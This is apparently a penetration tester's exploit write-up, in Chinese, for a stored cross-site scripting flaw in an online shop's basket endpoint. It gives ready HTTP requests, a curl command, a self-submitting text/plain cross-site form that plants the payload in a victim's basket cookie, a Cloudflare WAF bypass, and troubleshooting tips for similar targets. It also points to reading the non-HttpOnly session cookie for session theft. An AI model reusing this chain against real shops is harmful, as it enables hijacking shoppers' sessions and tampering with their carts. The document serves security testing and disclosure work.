# 商城购物车 tutar 字段 output encoding validation（加购接口未编码回显 + text/plain 跨站零点击投递 + 购物车持久化复执行）

## 结论
`POST /basket/addBasket` 把请求体当 JSON 解析，`tutar`（单价）不做 HTML 编码即写回 `Content-Type: text/html` 的响应；
同一个值随购物车状态持久化，在 `/sepetim`、`/hizlial`、`/giris/hizlisatinal` 的原文本节点再次原样渲染并在真实浏览器执行。
服务端不校验 Content-Type，因此可用 `enctype=text/plain` 的跨站表单在 `Origin: null` 下产出**合法 JSON** 并零点击投递；
该 `text/plain` 通道还顺带绕过只检查 urlencoded/multipart 体部的 Cloudflare WAF。

## 前置条件
- 任意游客会话：`GET /kayitol` → `Set-Cookie: PHPSESSID=<32hex>; path=/`（实测**无 HttpOnly**，可被 JS 读取）
- 一个在售 `productID` 及其真实单价（做基线，证明响应来自真实商品数据）
- 验证者可控页面：`file://` 或任意 http/https 源即可（无 CSRF token、无 Origin 校验）
- 真实浏览器（headless Chromium/Playwright 足够）用于确认执行，不能只看响应体里有没有尖括号

## 步骤 1：基线 —— text/plain 原始体被当 JSON 解析，tutar 未编码
```
POST /basket/addBasket HTTP/2
Host: <TARGET>
Content-Type: text/plain

{"productID":6043,"productType":1,"counts":1,"secenekler":[],"tutar":"<img src=x onerror=document.title='X1'>","x":"="}\r\n
```
判据：
- `HTTP/2 200`，`content-type: text/html; charset=utf-8`
- 响应体**两次**出现字面 `"tutar":"<img src=x onerror=document.title='X1'>"`（未实体化）
- 同时 `productPrice`/`productTotalPrice` 为真实商品价（如 12.35），说明确实按业务逻辑处理，不是兜底错误页

> curl 一发版：
> ```
> curl -sS -k --noproxy '*' -D hdr.txt -o body.txt -X POST 'https://<TARGET>/basket/addBasket' \
>   -H 'Content-Type: text/plain' \
>   --data-raw '{"productID":6043,"productType":1,"counts":1,"secenekler":[],"tutar":"<img src=x onerror=document.title=\u0027X1\u0027>","x":"="}'
> grep -c '<img src=x' body.txt     # 期望 2
> ```

## 步骤 2：跨站零点击投递（enctype=text/plain 表单技巧）
原理：`text/plain` 表单提交时，浏览器把每个字段拼成 `name=value\r\n`。
把「JSON 前缀 + 打开一个字符串」塞进 `name`，把「闭合字符串 + JSON 尾」塞进 `value`，
浏览器自动插入的那个 `=` 就恰好落在 `"x":"` 与 `"}` 之间，形成 `"x":"="` 这个合法 JSON 字符串。

```html
<!-- 验证者页：保存为 payload_form.html，用 file:// 打开或放到任意站点 -->
<form id="f" method="POST" action="https://<TARGET>/basket/addBasket" enctype="text/plain">
  <input type="hidden"
         name='{"productID":6043,"productType":1,"counts":1,"secenekler":[],"tutar":"<img src=x onerror=document.title=&#39;X1&#39;>","x":"'
         value='"}' />
</form>
<script>document.getElementById('f').submit();</script>
```

实际发出的请求（抓包核对，逐字节与步骤 1 一致）：
```
content-type: text/plain
origin: null
{"productID":6043,"productType":1,"counts":1,"secenekler":[],"tutar":"<img src=x onerror=document.title='X1'>","x":"="}\r\n
```
判据：落地页 `FINAL_URL=https://<TARGET>/basket/addBasket`，`document.title === 'X1'`（onerror 已在目标源执行），
`document.cookie` 可读到 `PHPSESSID`（非 HttpOnly），DOM 中存在 `<img src="x" onerror="document.title='X1'">`。

Playwright 侧要点：`page.goto('file:///.../payload_form.html')`，等 `wait_for_function("document.title==='X1'")`，
再读 `document.cookie` / `document.images` 作为证据；不要只截响应文本。

## 步骤 3：持久化 —— 购物车状态里带着载荷
把 `tutar` 设为 `12.35<img src=x onerror=document.title='X1'>` 再加购，随后：
```
GET /sepetim        → <span class="text-dark">12.35<img src=x onerror=document.title='X1'> TL</span>
GET /hizlial        → 同样原样出现（各 1 处）
GET /giris/hizlisatinal → 同样原样出现
```
真实 Chromium 再次打开 `/sepetim`：`title='X1'`，`document.images` 中存在 `<img src="x" onerror="...">`。

持久化载体是客户端 Cookie：**只带 `InBasket`、去掉 `PHPSESSID`** 再请求 `/sepetim`，载荷仍原样渲染
（说明购物车明细存在客户端 Cookie 中，服务端直接采信；`Set-Cookie` 里 `InBasket` 与 `PHPSESSID` **均无 HttpOnly**）。
→ 攻击链：一条跨站 POST 把载荷种进受害者浏览器的 `InBasket`，受害者之后任何一次访问 `/sepetim`（或结算页）都在目标源执行。

## 步骤 4：上下文对照（哪里能打、哪里打不了）
| 上下文 | 表现 | 可利用性 |
|---|---|---|
| `span` 文本节点（`/sepetim`、`/hizlial`、`/giris/hizlisatinal`） | 原样输出，未编码 | 可执行（本条主链） |
| `data-fiyat` / `data-productPrice` 属性 | 引号被实体化为 `&quot;` | 不可闭合属性，`" autofocus onfocus=...` 打不动 |
| 内联 script 内的 JSON 字符串 | 双引号按 `\"` 转义 | 未形成脚本逃逸（不要在这里浪费时间） |

## 步骤 5：WAF 对照（投递面差异，不是应用防护）
```
Content-Type: application/x-www-form-urlencoded  → 403, 4546B（Cloudflare blocked 页）
Content-Type: multipart/form-data                → 403, 4547B
Content-Type: text/plain                         → 200, 原样落库并执行
```
说明该 CF 规则只看 urlencoded/multipart 的体部；`text/plain` 既是投递载体也是 WAF 旁路。
打同类目标时先做这组三连对照，能快速判断「表单投递是否可行」。

## 失败时的常见原因
- **响应 200 但页面里搜不到 payload**：`tutar` 可能被强转成数字（`floatval`），payload 首字符必须是数字（用 `12.35<img ...>` 而不是纯 `<img ...>`）才能通过数字校验并原样拼接；先用步骤 1 的纯 payload 判断有没有数字校验。
- **被 403 挡**：换成 `text/plain`；若仍 403，看是不是边缘层按 UA/路径拦（curl 加真实 Chrome UA 复测），或需要固定出口 IP（代理池逐请求换 IP 会触发挑战页，得到假 200）。
- **浏览器没执行**：检查是否真的落在文本节点（属性 `data-fiyat` 已实体化，不能据此判否）；用 `document.images` 和 `title` 而不是 `page.content()` 判断。
- **表单提交后 body 不是合法 JSON**：`=` 必须落在字符串内部 —— `name` 以 `,"x":"` 结尾、`value` 以 `"}` 开头；payload 里的单引号在 HTML 属性内用 `&#39;`。
- **cookie 拿不到**：`PHPSESSID` 若被加了 HttpOnly 则 `document.cookie` 为空，此时只能做 UI 伪造/DOM 篡改，不能直接会话窃取；先看 `Set-Cookie` 有没有 HttpOnly。

## 影响与边界
- 已实测：跨站零点击写入持久化载荷、在目标源执行任意 JS、读取非 HttpOnly 的 `PHPSESSID`（会话骑乘面）。
- 未实测：真实登录会员/管理员会话下的账号接管（本次未取得），外带到外部监听未做（本机回连被 Chrome Private Network Access 阻断，属环境限制）。
- 报告口径按 Critical 的「会话窃取 + 持久化」写，但必须注明未完成端到端 ATO 实测。